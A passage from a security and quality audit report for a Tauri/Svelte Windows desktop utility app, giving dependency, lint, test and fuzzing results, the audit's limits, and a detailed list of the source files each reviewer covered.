| `cargo deny check` (config `src-tauri/deny.toml`) | advisories: FAILED only on the same unmaintained `chrono`. Licenses: FAILED for 5 transitive MPL-2.0 crates (`cssparser`, `cssparser-macros`, `dtoa-short`, `selectors` via `tauri-utils`/`dom_query`; `option-ext` via `dirs`), which need the owner's decision under AGENTS.md rule 4 (MPL-2.0 is file-level copyleft and is used unmodified; no source change is needed to comply, but a notice is advisable). `kit` itself has no `license` field in `Cargo.toml` (cargo-deny reports "unlicensed"). Bans: duplicate `windows-threading` (0.1.0 and 0.2.1) only. Sources ok. |
| `npm audit` | 0 vulnerabilities |
| `npm outdated` | `svelte` 5.61.1 → 5.63.0, `marked` 18.4.2 → 18.4.4, `svelte-check` 4.8.1 → 4.8.2 (patch/minor); majors behind: `vite` 6 → 8, `typescript` 5.9 → 7, `pdfjs-dist` 4 → 6, `@sveltejs/vite-plugin-svelte` 5 → 7 (not security advisories) |
| `cargo clippy --all-targets` | 49 default warnings (style only: `chunks_exact` with constant size ×11, `sort_by_key` ×4, too many arguments ×3, needless returns/conversions); no correctness lints |
| `cargo clippy -- -W clippy::pedantic` | about 900 warning lines, reviewed, not applied blindly; the useful ones were the lossy-cast and `indexing_slicing` classes, which fed the panic review (RC-09, RM-18, RN-05, RN-27) |
| Panic surface | 191 `unwrap()`/`expect(` calls and 186 `unsafe` mentions across `src-tauri/src`; each module reviewer checked the ones reachable from user input (see RN-05 `pct_decode`, RC-09 clipboard read, RM-18 `audioviz_frames`, RN-27 null slice) |
| Parser fuzz/property pass | reviewer ran malformed/huge/Unicode/CRLF/BOM/NaN inputs and timing scripts through the subtitle, hosts, CSV/JSON/YAML/TOML/XML, cron, CIDR, URL, mock-data, time/date, SQL/HTML minify, extractor and file-type parsers (findings PA-xx, the High ones with a runnable repro) |
| `cargo test --lib` | 70 passed, 0 failed, 3 ignored (the ignored ones are the expected-to-fail regression tests below) |
| `cargo test --lib -- --ignored` | 3 of 3 fail as expected: `oauth::decoding_never_panics_on_multibyte_text`, `envvars::a_variable_name_cannot_add_lines_to_the_reg_file` (new), `audit_tests::two_callers_never_get_the_same_output_path` |
| `node scripts/unit/audit-regress.test.ts` | 8 expected failures (XFAIL), 0 fixed, 0 real failures: colour and time option injection, passwords in the MCP log, MCP "Always allow" by name (×2), Data Converter big integers and XML numbers, SQL minifier (new) |

## Limits of this audit

- Reviewers read code statically; findings marked `[INFERENCE]` depend on Windows or WebView2 behaviour that was not run (for example the UAC/TOCTOU case, `SHFileOperation` size limits, the cmd.exe quoting repro was done outside Rust).
- Test scripts: about half of the large e2e/CDP scripts (`ai-*`, `changes`, `bulk-metadata`, `p2*`, `phase4b`, `song-id`, `setup`, `oauth`, `ui-audit`) and the pure-logic unit tests were pattern-scanned for side effects and exit codes, not read line by line. See the appendix.
- The app itself was not run as part of this audit (no UI walk-through); UI findings come from reading components.

## Appendix: files covered per reviewer

### Rust core (commands, processes, files, clipboard)

app/src-tauri/src/lib.rs, fsops.rs, paths.rs, clipboard.rs, exiftool.rs, extra.rs, pdfimg.rs, printpdf.rs, ocrwords.rs, encoders.rs, hotkey.rs, tts.rs, crypto.rs, native.rs, main.rs; app/src-tauri/Cargo.toml, build.rs; also read for cross-checks: app/src-tauri/tauri.conf.json, capabilities/default.json, engines.rs (busy_with, engine_dir), parts of DownloadTool.svelte, SongIdTool.svelte, SettingsMcp.svelte, backend.ts; tauri 2.13.1, lopdf 0.48.0 and image 0.25.10 sources (registry).

### Rust system tools (Windows tweaks, uninstall, eject, hosts/env, ports)

- app/src-tauri/src/system.rs (all 2185 lines)
- app/src-tauri/src/envvars.rs (all 519 lines)
- app/src-tauri/src/hostsfile.rs (all 417 lines)
- app/src-tauri/src/ports.rs (all 465 lines)
- Context only: app/src/lib/envvars.ts (parseImport/validName), EnvVarsTool.svelte importFile, EjectTool.svelte, ports.ts CRITICAL mirror

### Rust storage, system info, engines, audio

- app/src-tauri/src/storage.rs (full)
- app/src-tauri/src/sysinfo.rs (full)
- app/src-tauri/src/engines.rs (full)
- app/src-tauri/src/audioviz.rs (full, incl. tests)
- context only (not audited, so findings elsewhere not claimed): src/lib/engineupdate.ts, src/lib/engines.svelte.ts (install/activate flow), src-tauri/src/ai.rs (`send`/`read_body`: no redirect-host re-check, no size cap), StorageTool.svelte, DiskSpeedTool.svelte, SpectrogramTool.svelte (open/teardown)

### Rust network, MCP transports, Tauri config, release workflow

- app/src-tauri/src/ai.rs
- app/src-tauri/src/oauth.rs
- app/src-tauri/src/currency.rs
- app/src-tauri/src/netspeed.rs
- app/src-tauri/src/songid.rs
- app/src-tauri/src/mcp.rs (all of it, including the tests; none of them cover a junction cycle, a junction-cycle walk, or concurrent restarts)
- app/kit-mcp/src/main.rs, app/kit-mcp/Cargo.toml
- app/src-tauri/tauri.conf.json, app/src-tauri/capabilities/default.json, app/src-tauri/build.rs, app/src-tauri/Cargo.toml
- app/src-tauri/src/printpdf.rs (window creation part), app/src-tauri/src/system.rs:800-850 (Dead Pixel window), app/src-tauri/src/lib.rs:600-720 (setup, handler list), native.rs `shell_open`/`ensure_webview2`/`announce_running`
- .github/workflows/release.yml, app/scripts/fetch-engines.sh, app/scripts/build-mcp.mjs
- app/src/lib/mcp/server.ts, catalog.ts, headless.ts, runtime.svelte.ts, settings.ts
- app/src/components/SettingsMcp.svelte, McpPrompt.svelte, PixelTest.svelte, main.ts
- Tauri 2.13.1 `webview/mod.rs` (ACL / remote-origin handling) for the print-window claim

### Frontend libraries: AI, MCP, OAuth, updates, settings, secrets

Fully read: app/src/lib/ai.ts, aiclient.svelte.ts, aimodels.svelte.ts, aimodels.ts, aimodels/faces.models.ts, aimodels/removebg.models.ts, aimodels/transcribe.models.ts, aimodels/tts.models.ts, aisetup.svelte.ts, aitransport.ts, asksession.ts, backend.ts, engines.svelte.ts, engineupdate.ts, oauth.ts, oauthrun.svelte.ts, deepl.ts, currency.ts, songid.ts, songidplan.ts, songsig.ts, setup.ts, state.svelte.ts, migrate.ts, jobs.svelte.ts, handoff.ts, keys.svelte.ts, keybinds.ts, hotkey.ts, notify.svelte.ts, system.ts, sysinfo.ts, envvars.ts, mcp/catalog.ts, mcp/headless.ts, mcp/runtime.svelte.ts, mcp/server.ts, mcp/settings.ts, autorun.ts, recorder.svelte.ts, search.ts, toolkit.ts, tooltips.ts, icons.ts, app/src/main.ts, app/src/App.svelte.
Read for cross-checks only (not audited): tools/media2.ts, tools/p2b.ts, tools/docs.ts (option use), components/McpPrompt.svelte, components/tools/SongIdTool.svelte (artwork), src-tauri/src/engines.rs (`engine_install`), src-tauri/src/lib.rs (`file_size`), tauri.conf.json (CSP).

### Parsers and pure-logic libraries (fuzz pass)

app/src/lib/subtitles.ts, subtitles-translate.ts, hosts.ts, dataconv.ts, cron.ts, cidr.ts, ports.ts, filetype.ts, numbase.ts, textlines.ts, timedate.ts, holidays.ts, colors.ts, codefmt.ts, markup.ts, crypto.ts, ico.ts, bm25.ts, retrieval.ts, bpmkey.ts, spectro.ts, sqliteview.ts, exifview.ts, exiftoolview.ts, metastrip.ts, tagwrite.ts, doctext.ts, doctextload.ts, extractor.ts, texttranslate.ts, summarize.ts, mockdata.ts, mockdata-locales.ts (data tables skimmed; phone and structure checked), imageadjust.ts, imaging.ts, media.ts, previewfile.ts, screens.ts, encoder.svelte.ts, encodermap.ts, onnx.ts, onnx.worker.ts, faces.ts, facesrun.ts, facesvideo.ts, autoblur.ts, removebg.ts, removebgrun.ts, ocrpdf.ts.
Read for tracing only: app/src/lib/mcp/catalog.ts (resolveOptions), lib/tools/p2b.ts and images.ts (callers), components/tools/MetadataTool.svelte (stageAdd/write), components/tools/converters/crypto/Calculator.svelte, src-tauri/src/exiftool.rs (arg file), src-tauri/src/lib.rs (remove_file).

### File tools (ffmpeg/qpdf/7-Zip/ExifTool command building)

Fully read: `app/src/lib/tools/index.ts`, `files.ts`, `video.ts`, `audio.ts`, `images.ts`, `pdf.ts`, `pdfedit.ts`, `docs.ts`, `media2.ts`, `p2b.ts`, `ai/index.ts`, `ai/askdoc.tool.ts`, `ai/blurfaces.tool.ts`, `ai/removebg.tool.ts`, `ai/summarize.tool.ts`, `ai/transcribe.tool.ts`, `ai/translator.tool.ts`, `ai/tts.tool.ts`, `ai/ocrpdf.tool.ts`.
Read as far as needed to trace: `lib/jobs.svelte.ts`, `lib/media.ts`, `lib/videoencode.ts`, `lib/types.ts`, `lib/imageadjust.ts`, `lib/mcp/catalog.ts` (resolveOptions/visible), `lib/mcp/server.ts` (runFile), `lib/backend.ts` (path helpers, bindings), `components/FileTool.svelte` (start()), `src-tauri/src/lib.rs` (unique_path, remove_file, make_output_dir, cancel_process), `printpdf.rs`, `fsops.rs` (move_path), `extra.rs` (split/join), `ai.ts` (aiNetState).
Registry check (static): 80+ ToolDef ids are unique across `tools/*.ts`, `ai/*`, `index.ts` customTools; every tool has a `network` value.

### Shared components, settings, dialogs

app/src/components/: AdjustImagePreview.svelte, BoxLayer.svelte, CompareImages.svelte, CompressImagesPreview.svelte, CompressPdfPreview.svelte, CompressVideoPreview.svelte, EngineDialog.svelte, FileTool.svelte, Home.svelte, Icon.svelte, JobView.svelte, JobsDrawer.svelte, KeyField.svelte, Keybinds.svelte, MarkupEditor.svelte, McpPrompt.svelte, ModelDialog.svelte, NetworkBadge.svelte, Notifications.svelte, Options.svelte, Palette.svelte, PdfPage.svelte, PixelTest.svelte, ProviderKey.svelte, Settings.svelte, SettingsAi.svelte, SettingsEngines.svelte, SettingsMcp.svelte, Setup.svelte (script, markup, and the first part of the style block), Sidebar.svelte, StabilizePreview.svelte, TitleBar.svelte, ToolBadges.svelte, ToolHeader.svelte, VideoCompare.svelte, WatermarkPreview.svelte.
Cross-checked for context only: lib/previewfile.ts, lib/mcp/{runtime.svelte,server,catalog,settings}.ts, lib/engines.svelte.ts, lib/aimodels.svelte.ts, lib/aiclient.svelte.ts, lib/state.svelte.ts (addFiles), lib/media.ts (filterPath), src-tauri/src/{ai.rs (ai_open, ai_key_set), lib.rs (open_path), clipboard.rs}.

### Tool screens

Every file in app/src/components/tools was read in full, apart from the style blocks and the markup of the tools listed under "Skimmed" below.

Top level: PasswordTool, SongIdTool, DownloadTool, SpectrogramTool, SqliteViewerTool, BpmKeyTool, ColorToolsTool, TagEditorTool, MockDataTool, RecordTool, ScreenshotTool, ImageMarkupTool, Base64Tool, PdfOrganizeTool, DiffTool, JsonTool, CsvJsonTool, WordCounterTool, CoordinateTool, JwtTool, WebPdfTool, QrTool, BatchRenameTool, OrganizeTool, UrlTool, CleanLinksTool, DuplicatesTool, ExifViewerTool, MetadataTool, DataConvertTool, CodeFormatTool, ExtractorTool, CronTool, CidrTool, NumberBaseTool, TextLinesTool, BeautifyTool, PdfSignTool, PdfFormTool, PdfRedactTool, PdfCropTool, TimestampTool, UnicodeTool, LoremTool, CaseTool, RegexTool, UuidTool (.svelte).

ai/: AiStatus, AskDocTool, BlurFacesTool, BlurFacesStage, RemoveBgTool, SummarizeTool, TranscribeTool, TranslatorFiles, TranslatorGlossaries, TranslatorText, TranslatorTool, TtsTool, translatorState.svelte.ts.

system/: PortsTool, EnvVarsTool, MouseTool, ClipboardTool, SysInfoTool, HostsTool, NetSpeedTool, UnblockTool, DisplayTool, UninstallTool, WifiTool, TweaksTool, EjectTool, StartupTool, DiskSpeedTool, StorageTool, DeadPixelTool, CleanKeyboardTool, PresentationTool, KeepAwakeTool.

spectrogram/: api.ts, compute.ts, player.ts, spectro.worker.ts (draw.ts not read).

converters/: CryptoTool, CurrencyTool, UnitTool (script), crypto/api.ts, crypto/Converter, crypto/PriceChart, currency/api.ts, timedate/opts.ts, ZonePicker, HolidayPicker, ClockTab, PlannerTab, ConvertTab, CalcTab, InfoTab (scripts).

Second pass (gap closed): converters/TimeDateTool.svelte, converters/crypto/Calculator.svelte, converters/currency/Converter.svelte, History.svelte, Calculator.svelte and spectrogram/draw.ts were read in full, and every `src=`/`href`/`{@html}` sink in the markup of all tool files was grepped. No new findings (UB-28+ none): no untrusted string reaches an HTML sink, and the remote `<img src>` loads (Download, Song ID) are already in UB-27. Every file in app/src/components/tools has now been read.

Supporting code read to verify claims: lib/tools/pdfedit.ts (findText/redactPdf), lib/exiftoolview.ts (arg building), lib/sqliteview.ts (csv/query), lib/recorder.svelte.ts (`startAudioRecording`), lib/toolkit.ts, lib/backend.ts exports, src-tauri fsops.rs (`recycle`, `move_path`), lib.rs (`open_path`, `unique_path`, `remove_file`, `expand_paths`, `default_output_root`), songid.rs (`songid_open`), tauri.conf.json (CSP).

### Tests, scripts and the release process

Fully read: .gitignore, app/.gitignore, .github/workflows/release.yml, app/package.json, app/vite.config.ts, app/svelte.config.js, app/tsconfig.json, app/src-tauri/tauri.conf.json, app/src-tauri/capabilities/default.json, app/src-tauri/deny.toml (head), README.md, LICENSE (head), app/scripts/build-portable.mjs, build-mcp.mjs, fetch-engines.sh, cdp.mjs, eval.mjs, download-test.mjs, reveal-test.mjs, e2e-p2b.mjs, release-p2b-check.mjs, print-check.mjs, rec-debug.mjs, shot-tool.mjs, open-all-tools.mjs, mock-llm.mjs, mock-oauth.mjs, mock-crypto.mjs, mock-engines.mjs (first 80 lines), mcp-test.mjs (lines 15-303), mcp-sdk-test.mjs, portable-test.mjs, release-smoke.mjs, system-test.mjs (lines 1-165, 160-500 sections), e2e.mjs (1-120, 262-363), ytdlp-ondemand-test.mjs (1-50), engine-update-test.mjs (40-60), gen-tools-md.mjs, make-fixtures-p2.py (head), songsig-oracle.py (head), scripts/unit/audit-regress.test.ts, engineupdate.test.ts, tooltips.test.ts, mcp.test.ts (160-200); headers, harness, exit-code handling and side-effect greps of all other scripts/*.mjs and scripts/unit/*.test.ts (ai, askdoc, autoblur, batch-a/b/c, bpmkey, changes, crypto, currency, deepl, encoder, envvars, faces, hosts, keybinds, metastrip, mockdata, oauth, ocrpdf, p2b-media, ports, removebg, search, setup, songid, songidlink, spectro, summarize, sysinfo, system, timedate, transcribe, tts, units); test fixtures (every tracked file scanned with ExifTool; SOURCE.md files read); `git ls-files` listing, tracked-file greps for personal data/secrets, history greps. Not read line-by-line (pattern-scanned only): bodies of the large ai-*/changes/bulk-metadata/p2*/phase4b/song-id/setup/oauth/ui-audit e2e scripts and the bodies of the pure-logic unit tests; findings for those are limited to harness/side-effect patterns.

